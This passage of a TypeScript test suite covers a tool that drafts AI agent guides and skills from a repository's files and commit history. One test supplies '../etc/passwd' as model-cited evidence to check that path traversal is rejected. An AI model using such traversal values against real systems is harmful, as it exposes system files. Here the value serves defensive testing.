		...Array.from({ length: 200 }, (_, i) => ({ path: `docs/n${i}.md`, type: "blob", sha: "e".repeat(40), size: 10 })),
		{ path: "zz/AGENTS.md", type: "blob", sha: "a".repeat(40), size: 10 },
		{ path: "package.json", type: "blob", sha: "b".repeat(40), size: 10 },
		{ path: "CLAUDE.md", type: "blob", sha: "c".repeat(40), size: 10 },
		{ path: "AGENTS.md", type: "blob", mode: "120000", sha: "d".repeat(40), size: 9 },
		{ path: "vendor/lib", type: "commit", mode: "160000", sha: "f".repeat(40), size: null },
	];
	const app = {
		withToken: async (_i: string, _s: unknown, step: (t: string) => Promise<unknown>) => step("t"),
		scanFiles: async (...args: Parameters<GithubApp["scanFiles"]>) => {
			const { paths } = args[4](tree as never, false);
			return {
				commit: "1".repeat(40),
				files: paths.map(path => ({ path, text: path === "AGENTS.md" ? "CLAUDE.md" : path })),
				incomplete: false,
			};
		},
		readBlobs: async () => ({ files: [], cut: false }),
	} as unknown as GithubApp;
	const turn: { app: GithubApp; repository: never; commit: string; scan?: SetupScan } = {
		app,
		repository: { owner: "acme", name: "app", id: "1" } as never,
		commit: "1".repeat(40),
	};
	// A filing citing 200 unrelated files: the existing guide and the manifest are read all the same.
	const scan = await scanSetupRepository(turn, "9", new Set(tree.slice(0, 200).map(f => f.path)));
	assert.ok(scan.read.has("zz/AGENTS.md") && scan.read.has("package.json"));
	assert.equal(scan.tried.size, 160);
	assert.equal(scan.links.get("AGENTS.md"), "a symbolic link to CLAUDE.md");
	assert.equal(scan.links.get("vendor/lib"), "a submodule");
	assert.ok(!scan.read.has("AGENTS.md") && !scan.paths.includes("AGENTS.md"));
});

test("the wiring history pairs files changed together and skips bulk commits", () => {
	const log = [
		["a1", "2026-11-03", "Add the csv writer", "src/csv.ts", "src/index.ts", "test/csv.test.ts", "README.md"],
		["a2", "2026-11-02", "Fix the csv writer", "src/csv.ts", "test/csv.test.ts", "src/removed.ts"],
		["a3", "2026-11-01", "Add the json writer", "src/json.ts", "src/index.ts", "test/csv.test.ts", "src/csv.ts"],
		["a4", "2026-10-30", "Reformat", ...Array.from({ length: 13 }, (_, i) => "lib/f" + i + ".ts")],
	]
		.map(([sha, date, subject, ...files]) => "\x1e" + sha + "\x1f" + date + "\x1f" + subject + "\n" + files.join("\n"))
		.join("\n");
	const commits = parseCommitLog(log);
	assert.deepEqual(commits[1], {
		sha: "a2",
		date: "2026-11-02",
		subject: "Fix the csv writer",
		files: ["src/csv.ts", "test/csv.test.ts", "src/removed.ts"],
	});
	const tracked = new Set([
		"src/csv.ts",
		"src/index.ts",
		"src/json.ts",
		"test/csv.test.ts",
		"README.md",
		...Array.from({ length: 13 }, (_, i) => "lib/f" + i + ".ts"),
	]);
	const history = historyEvidence(commits, tracked, ["src", "lib"]);
	assert.equal(history.bulkCommitsSkipped, 1);
	assert.deepEqual(history.coChangePairs[0], {
		files: ["src/csv.ts", "test/csv.test.ts"],
		count: 3,
		examples: ["Add the csv writer", "Fix the csv writer", "Add the json writer"],
	});
	// Untracked and non-source files never pair.
	assert.ok(history.coChangePairs.every(p => !p.files.includes("src/removed.ts") && !p.files.includes("README.md")));
	// The csv, index and test group changed together twice: groups need three.
	assert.deepEqual(history.coChangeGroups, []);
	assert.deepEqual(history.mostChanged[0], { file: "src/csv.ts", commits: 3 });
	assert.deepEqual(
		history.recentByFolder.src.map(c => c.commit),
		["a1", "a2", "a3"],
	);
	assert.deepEqual(
		history.recentByFolder.lib.map(c => c.commit),
		["a4"],
	);
	const prompt = wiringPrompt(history, { name: "team/project", commit: "c".repeat(40) });
	assert.match(prompt, /recipe: to add or change X/);
	assert.ok(prompt.includes(JSON.stringify(history)));
});

test("wiring notes keep only evidence that resolves to a nonblank tracked line", () => {
	const tracked = new Set(["src/index.ts", "src/csv.ts"]);
	const reply =
		"I read the code.\n```json\n" +
		JSON.stringify([
			{
				kind: "registration",
				title: "Writers are listed in the index",
				note: "Export a new writer from src/index.ts.",
				evidence: [
					{ file: "repo/src/index.ts", line: 2 },
					{ file: "src/missing.ts", line: 1 },
					{ file: "../etc/passwd", line: 1 },
					{ file: "src/csv.ts", line: 0 },
				],
			},
			{ kind: "trap", title: "Blank", note: "Points at a blank line.", evidence: [{ file: "src/csv.ts", line: 9 }] },
			{ kind: "overview", title: "Tour", note: "Not a wiring kind.", evidence: [{ file: "src/csv.ts", line: 1 }] },
			{ kind: "tests", title: "No evidence", note: "Run the tests.", evidence: [] },
		]) +
		"\n```";
	const parsed = parseWiringReply(reply, tracked);
	assert.equal(parsed.returned, 4);
	assert.deepEqual(
		parsed.notes.map(n => [n.kind, n.evidence]),
		[
			["registration", [{ file: "src/index.ts", line: 2 }]],
			["trap", [{ file: "src/csv.ts", line: 9 }]],
			["tests", []],
		],
	);
	const kept = resolveNotes(parsed.notes, new Map([["src/index.ts:2", "export * from './csv.js';"]]));
	assert.deepEqual(
		kept.map(n => n.title),
		["Writers are listed in the index"],
	);
	assert.equal(parseWiringReply("No JSON here.", tracked).notes.length, 0);
	assert.equal(wiringDraftLines([]), "");
	const lines = wiringDraftLines(kept);
	assert.match(lines, /## Change recipes/);
	assert.match(lines, /## Traps/);
	assert.match(lines, /"evidence":\["src\/index.ts:2"\]/);
});

test("the wiring turn reads only, resolves its evidence in the checkout and never fails setup", async () => {
	const tracked = new Set(["src/index.ts"]);
	const history = historyEvidence([], tracked, []);
	const runs: string[] = [];
	const sandbox = {
		run: async (command: string, options: { stdin?: string } = {}) => {
			runs.push(command);
			const rows = (options.stdin ?? "")
				.split("\n")
				.filter(Boolean)
				.map(ref => {
					const [line, file] = ref.split(":");
					return `${line}:${file}\t${file === "src/index.ts" && line === "2" ? "export * from './csv.js';" : ""}`;
				});
			return { exitCode: 0, timedOut: false, aborted: false, stdout: rows.join("\n") + "\n", stderr: "" };
		},
	} as unknown as import("../server/src/sandbox/api.js").SandboxHandle;
	const outer = new AbortController();
	const setup = {
		repository: { name: "team/project", commit: "c".repeat(40) },
		directory: "/tmp/wlp-transport-x",
		sandbox,
		signal: outer.signal,
		events: "windlass" as "windlass" | "acp",
		redact: (s: string) => s.replaceAll("saved-value", "[redacted]"),
		excluded: (text: string) => text.includes("Use the staging database"),
	};
	const notes = [
		{
			kind: "recipe",
			title: "Add a writer",
			note: "Export it from the index.",
			evidence: [{ file: "src/index.ts", line: 2 }],
		},
		{ kind: "trap", title: "Gone", note: "Points nowhere.", evidence: [{ file: "src/index.ts", line: 40 }] },
		{
			kind: "trap",
			title: "Quotes a note",
			note: "Use the staging database for tests.",
			evidence: [{ file: "src/index.ts", line: 2 }],
		},
	];
	const seen: import("../server/src/sandbox/api.js").RunTurnInput[] = [];
	const ended = {
		exitCode: 0,
		aborted: false,
		timedOut: false,
		windlassSessionId: "wiring",
		summary: null,
		stderrTail: "",
		failure: null,
	};
	const input = {
		prompt: "draft prompt",
		windlassSessionId: "drafter",
		signal: AbortSignal.any([outer.signal]),
		onSetup: async () => "filed",
		// A platform tool added after the pass was written: it is not named among the callbacks the pass keeps.
		onLaterTool: async () => "called",
		onQuestion: async () => ({}),
		onEvent: () => {},
	} as unknown as import("../server/src/sandbox/api.js").RunTurnInput;
	const result = await runWiring({ history, tracked }, setup, input, async turn => {
		seen.push(turn);
		turn.onEvent?.({ type: "text.ended", data: { text: "saved-value\n```json\n" + JSON.stringify(notes) + "\n```" } });
		return ended;
	});
	assert.equal(seen[0].windlassSessionId, undefined);
	assert.equal(seen[0].onSetup, undefined);
	assert.equal("onLaterTool" in seen[0], false);
	assert.equal(typeof seen[0].onQuestion, "function");
	assert.equal(seen[0].signal, input.signal);
	assert.match(seen[0].prompt, /Collect notes of these kinds/);
	assert.deepEqual(
		result.notes.map(n => n.title),
		["Add a writer"],
	);
	assert.deepEqual(result.diagnosis.notes, { returned: 3, kept: 1, dropped: 2 });
	assert.equal(result.diagnosis.outcome, "ran");
	assert.equal(result.diagnosis.readOnly, "tools");
	assert.match(runs[0], /^cd -- '\/tmp\/wlp-transport-x\/repo'/);
	// An ACP agent: no onEvent (its harness refuses one) and no platform tool; its reply is read from its message
	// chunks, which the session still sees only as it sees any setup draft's updates.
	const passed: string[] = [];
	const acpInput = {
		prompt: "draft prompt",
		windlassSessionId: "drafter",
		signal: AbortSignal.any([outer.signal]),
		onSetup: async () => "filed",
		onAsk: async () => "asked",
		onRequestSecret: async () => "asked",
		onAcpUpdate: (update: AcpUpdate) => passed.push(update.sessionUpdate),
	} as unknown as RunTurnInput;
	const json = "```json\n" + JSON.stringify(notes) + "\n```";
	const acp = await runWiring({ history, tracked }, { ...setup, events: "acp" }, acpInput, async turn => {
		seen.push(turn);
		const chunk = (text: string): AcpUpdate => ({
			sessionUpdate: "agent_message_chunk",
			content: { type: "text", text },
		});
		turn.onAcpUpdate?.(chunk("Reading the index."));
		turn.onAcpUpdate?.({ sessionUpdate: "tool_call", toolCallId: "t1", title: "Read src/index.ts" });
		for (let at = 0; at < json.length; at += 40) turn.onAcpUpdate?.(chunk(json.slice(at, at + 40)));
		turn.onAcpUpdate?.({ sessionUpdate: "agent_thought_chunk", content: { type: "text", text: "[1]" } });
		return ended;
	});
	const acpTurn = seen.at(-1)!;
	assert.equal(acpTurn.onEvent, undefined);
	assert.ok(["onSetup", "onAsk", "onRequestSecret"].every(k => acpTurn[k as keyof RunTurnInput] === undefined));
	assert.equal(acpTurn.windlassSessionId, undefined);
	assert.deepEqual(
		acp.notes.map(n => n.title),
		["Add a writer"],
	);
	assert.deepEqual([acp.diagnosis.outcome, acp.diagnosis.readOnly], ["ran", "instruction"]);
	assert.deepEqual(passed, [
		"agent_message_chunk",
		"tool_call",
		...Array(Math.ceil(json.length / 40)).fill("agent_message_chunk"),
		"agent_thought_chunk",
	]);
	// Its own deadline or a failure leaves the draft without notes; stopping the setup stops it.
	const timedOut = await runWiring({ history, tracked }, setup, input, async () => ({ ...ended, timedOut: true }));
	assert.equal(timedOut.diagnosis.outcome, "timed_out");
	const failed = await runWiring({ history, tracked }, setup, input, async () => {
		throw Error("The engine could not start.");
	});
	assert.deepEqual([failed.diagnosis.outcome, failed.diagnosis.reason], ["failed", "The engine could not start."]);
	outer.abort();
	await assert.rejects(runWiring({ history, tracked }, setup, input, async () => ({ ...ended, aborted: true })));
});

test("guides keep targeted commands first, with change recipes and traps cited to the code", () => {
	const read = new Map([
		["package.json", '{"scripts":{"test":"node --test","lint":"eslint ."}}'],
		["index.js", "export { lint } from './src/lint.js';"],
		["src/lint.js", "export function lint() { return []; }"],
		["src/rules.js", "export const rules = [];"],
		["test/lint.js", "import { test } from 'node:test';"],
	]);
	const content =
		[
			"# Lint library",
			"## Quick commands",
			"Test one file by passing its path, such as `test/lint.js`, to `npm test`.",
			"### CI runs these",
			"Run `npm run lint`.",
			"## Key files",
			"- `index.js` exports the lint function.",
			"- `src/lint.js` implements lint.",
			"- `test/lint.js` holds the tests.",
			"## Change recipes",
			"- A new rule goes in `src/rules.js` and is exported from `index.js`.",
			"## Traps",
			"- `index.js` re-exports `src/lint.js`; renaming it breaks the export.",
		].join("\n") + "\n";
	const cite = (line: number, file: string) => ({ line, evidence: { file, line: 1 } });
	const draft = validateDraft(
		{
			score: answers().slice(0, 3),
			notes: [],
			files: [
				{
					kind: "guide",
					path: "AGENTS.md",
					content,
					lines: [
						cite(3, "package.json"),
						cite(5, "package.json"),
						cite(7, "index.js"),
						cite(8, "src/lint.js"),
						cite(9, "test/lint.js"),
						cite(11, "src/rules.js"),
						cite(13, "index.js"),
					],
				},
			],
		},
		{
			request: { areas: [], later: 0, noteIds: [], previous: null },
			notes: [],
			owner: "team",
			host: "github.com",
			paths: [...read.keys()],
			read,
			redact: (s: string) => s,
		},
	);
	assert.equal(draft.files.get("AGENTS.md"), content);
});

test("skills are kept only with a runnable check, and every drop records its reason", () => {
	const read = new Map([
		["index.js", "export { rules } from './src/rules.js';"],
		["src/rules.js", "export const rules = [];"],
	]);
	const skill = (name: string, check: string) => {
		const content = [
			"---",
			`name: "${name}"`,
			"description: >-",
			"  Add a lint rule.",
			"---",
			"",
			"## When to use",
			"Use when adding a lint rule.",
			"",
			"## Steps",
			"1. Add the rule to `src/rules.js`.",
			"2. Export it from `index.js`.",
			"",
			"## Check",
			"```sh",
			check,
			"```",
		].join("\n");
		return {
			kind: "skill",
			path: ".agents/skills/" + name + "/SKILL.md",
			content,
			lines: [8, 11, 12].map(line => ({
				line,
				evidence: { file: line === 12 ? "index.js" : "src/rules.js", line: 1 },
			})),
		};
	};
	const files = [skill("add-rule", "test -f src/rules.js"), skill("run-tests", "npm test")];
	const phase = new SetupPhase("model", s => s);
	const stats = phase.startSkillFiling(files, true);
	assert.ok(stats.proposals.every(p => p.reason === PENDING_REVIEW));
	const draft = validateDraft(
		{ score: answers().slice(0, 3), notes: [], files },
		{
			request: { areas: [], later: 0, noteIds: [], previous: null },
			notes: [],
			owner: "team",
			host: "github.com",
			paths: [...read.keys()],
			read,
			redact: (s: string) => s,
			revision: true,
		},
		stats,
	);
	assert.deepEqual([...draft.skills], [[".agents/skills/add-rule/SKILL.md", "pending"]]);
	assert.deepEqual(stats.staticallyRejected, [{ path: ".agents/skills/run-tests/SKILL.md", reason: UNRUNNABLE_CHECK }]);
	const dropped = stats.proposals.find(p => p.path.includes("run-tests"))!;
	assert.deepEqual([dropped.outcome, dropped.reason], ["dropped", UNRUNNABLE_CHECK]);
	assert.equal(phase.diagnosis().skills.filings[0].proposals[1].reason, UNRUNNABLE_CHECK);
	const exec = { exitCode: 2, timedOut: false, aborted: false, stdout: "", stderr: "" };
	assert.equal(
		smokeFailure("ls -- src/gone.js", {
			...exec,
			stderr: "ls: cannot access 'src/gone.js': No such file or directory\n",
		}),
		"Smoke check `ls -- src/gone.js` exited 2: ls: cannot access 'src/gone.js': No such file or directory",
	);
	assert.equal(smokeFailure("test -f src", { ...exec, exitCode: 1 }), "Smoke check `test -f src` exited 1.");
	assert.equal(smokeFailure("test -f src", { ...exec, timedOut: true }), "Smoke check `test -f src` timed out.");
	// With notes selected, neither the filed command nor what it printed is stored.
	assert.equal(
		smokeFailure("ls -- src/gone.js", { ...exec, exitCode: 2, stderr: "ls: src/gone.js: No such file" }, true),
		"Smoke check exited 2.",
	);
	// With skills turned off on the server, the draft is asked for none and any skill filed anyway is dropped with that reason.
	const off = new SetupPhase("model", s => s);
	const offStats = off.startSkillFiling([files[0]!], true);
	const offDraft = validateDraft(
		{ score: answers().slice(0, 3), notes: [], files: [files[0]!] },
		{
			request: { areas: [], later: 0, noteIds: [], previous: null, skills: false },
			notes: [],
			owner: "team",
			host: "github.com",
			paths: [...read.keys()],
			read,
			redact: (s: string) => s,
			revision: true,
		},
		offStats,
	);
	assert.equal(offDraft.skills.size, 0);
	assert.deepEqual(offStats.staticallyRejected, [
		{ path: ".agents/skills/add-rule/SKILL.md", reason: "Skills are turned off on this server." },
	]);
	const request = { areas: [], later: 0, noteIds: [], previous: null };
	assert.match(readinessPrompt({}, { ...request, skills: false }), /Draft no skills: file only the requested guides\./);
	assert.doesNotMatch(readinessPrompt({}, { ...request, skills: false }), /Draft up to five shared skills/);
	assert.match(readinessPrompt({}, request), /Draft up to five shared skills/);
	const note = {
		kind: "recipe" as const,
		title: "Add a rule",
		note: "Add it to the list.",
		evidence: [{ file: "src/rules.js", line: 1 }],
	};
	assert.doesNotMatch(wiringDraftLines([note], false), /Base each skill/);
	assert.match(wiringDraftLines([note]), /Base each skill/);
});

test("a running setup shows its latest step, and a late earlier step does not move it back", async () => {
	const sqlite = new DatabaseSync(":memory:");
	sqlite.exec(READINESS_TABLE);
	const db = { execute: async (q: string, ...args: SQLInputValue[]) => sqlite.prepare(q).all(...args) } as Parameters<
		typeof claimAssessment
	>[0];
	const view = () => repositoryReadiness(db, "repo", null, false);
	assert.equal((await view()).phase, null);
	await claimAssessment(db, "repo", "attempt", now);
	assert.deepEqual([(await view()).run, (await view()).phase], ["running", null]);
	await recordSetupProgress(db, "attempt", "install");
	assert.equal((await view()).phase, "install");
	await recordSetupProgress(db, "attempt", "learn");
	await recordSetupProgress(db, "attempt", "install");
	assert.equal((await view()).phase, "learn");
	await recordSetupProgress(db, "attempt", "guide");
	assert.equal((await view()).phase, "guide");
	await finishAssessment(db, "attempt", "Could not read repository.");
	await recordSetupProgress(db, "attempt", "guide");
	assert.deepEqual([(await view()).run, (await view()).phase], ["finished", null]);
	sqlite.close();
});

test("onboarding stages come from the latest attempt and the guide pull request, leaving out new repositories", async () => {
	const { PUBLICATION_TABLE } = await import("../server/src/repo-setup/notes.js");
	const sqlite = new DatabaseSync(":memory:");
	sqlite.exec(READINESS_TABLE);
	sqlite.exec(PUBLICATION_TABLE);
	const db = { execute: async (q: string, ...args: SQLInputValue[]) => sqlite.prepare(q).all(...args) } as Parameters<
		typeof claimAssessment
	>[0];
	const publish = (project: string, number: number, state: string, pushedAt: number) =>
		sqlite
			.prepare("INSERT OR REPLACE INTO setup_publication VALUES (?,?)")
			.run(
				project,
				JSON.stringify({ pull: { number, url: `https://github.com/o/r/pull/${number}`, state, pushedAt }, files: [] }),
			);
	const pull = (number: number) => ({ number, url: `https://github.com/o/r/pull/${number}` });
	const stages = async () =>
		Object.fromEntries((await onboardingStages(db, now)).map(({ project, ...stage }) => [project, stage]));

	await claimAssessment(db, "github:1", "running", now - 60_000);
	await recordSetupProgress(db, "running", "learn");
	await claimAssessment(db, "github:2", "reviewed", now - 3_600_000);
	await finishAssessment(db, "reviewed", { findings: [] });
	publish("github:2", 42, "open", now - 3_000_000);
	// A run that ended with an error stays failed even though an earlier guide was merged.
	await claimAssessment(db, "github:3", "merged", now - 7_200_000);
	await finishAssessment(db, "merged", "Could not read repository.");
	publish("github:3", 7, "merged", now - 7_000_000);
	// A guide pull request with no run on record is new, so it has no row.
	publish("github:4", 9, "closed", now);
	// A run that never ended and lost its lease was interrupted.
	await claimAssessment(db, "github:5", "lost", now - 24 * 3_600_000);
	await claimAssessment(db, "github:6", "closed", now - 5_000_000);
	await finishAssessment(db, "closed", { findings: [] });
	publish("github:6", 12, "closed", now - 4_000_000);
	// An open guide pull request waits for review whatever the latest run's error.
	await claimAssessment(db, "github:7", "erred", now - 2_000_000);
	await finishAssessment(db, "erred", "The push may not have completed.");
	publish("github:7", 15, "open", now - 2_500_000);
	assert.deepEqual(await stages(), {
		"github:1": { stage: "running", step: "learn", since: now - 60_000, pull: null, error: null },
		"github:2": { stage: "review", step: null, since: now - 3_000_000, pull: pull(42), error: null },
		"github:3": {
			stage: "failed",
			step: null,
			since: now - 7_000_000,
			pull: null,
			error: "Could not read repository.",
		},
		"github:5": {
			stage: "failed",
			step: null,
			since: now - 24 * 3_600_000,
			pull: null,
			error: "The setup check was interrupted.",
		},
		"github:6": { stage: "closed", step: null, since: now - 4_000_000, pull: pull(12), error: null },
		"github:7": { stage: "review", step: null, since: now - 2_500_000, pull: pull(15), error: null },
	});
	// Newest first, ties by key: github:10 sorts after github:3 by number, not before it as text.
	await claimAssessment(db, "github:10", "tied", now - 7_200_000);
	await finishAssessment(db, "tied", { findings: [] });
	publish("github:10", 11, "merged", now - 7_000_000);
	assert.equal((await stages())["github:10"]?.stage, "ready");
	assert.deepEqual(
		(await onboardingStages(db, now)).map(stage => stage.project),
		["github:1", "github:7", "github:2", "github:6", "github:3", "github:10", "github:5"],
	);

	// A new run on a repository whose guide waits shows as running until it ends, then as the guide to review again.
	await claimAssessment(db, "github:2", "rerun", now - 1_000);
	assert.equal((await stages())["github:2"]?.stage, "running");
	await finishAssessment(db, "rerun", { findings: [] });
	assert.equal((await stages())["github:2"]?.stage, "review");
	sqlite.close();
});

test("with Repo setup off, a head gets one neutral guide check that says nothing was checked", async () => {
	const created: { name: string; update: Record<string, unknown> }[] = [];
	let found: string | null = null;
	const app = {
		findCheckRun: async () => found,
		createCheckRun: async (
			_token: string,
			_owner: string,
			_name: string,
			_sha: string,
			update: Record<string, unknown>,
			name: string,
		) => {
			created.push({ name, update });
			return "9";
		},
		repositoryUrl: (owner: string, name: string) => `https://github.com/${owner}/${name}`,
	} as unknown as import("../server/src/github/app.js").GithubApp;
	const repo = { owner: "team", name: "project" } as import("../server/src/github/app.js").Repository;
	const head = "a".repeat(40);
	await postGuideCheckOff(app, "token", repo, head);
	assert.equal(created.length, 1);
	assert.equal(created[0].name, GUIDE_CHECK);
	assert.equal(created[0].update.status, "completed");
	assert.equal(created[0].update.conclusion, "neutral");
	assert.equal(created[0].update.external_id, "guides:" + head);
	assert.match((created[0].update.output as { summary: string }).summary, /Repo setup is turned off/);
	// A second delivery for the same head finds the run and posts no other.
	found = "9";
	await postGuideCheckOff(app, "token", repo, head);
	assert.equal(created.length, 1);
});
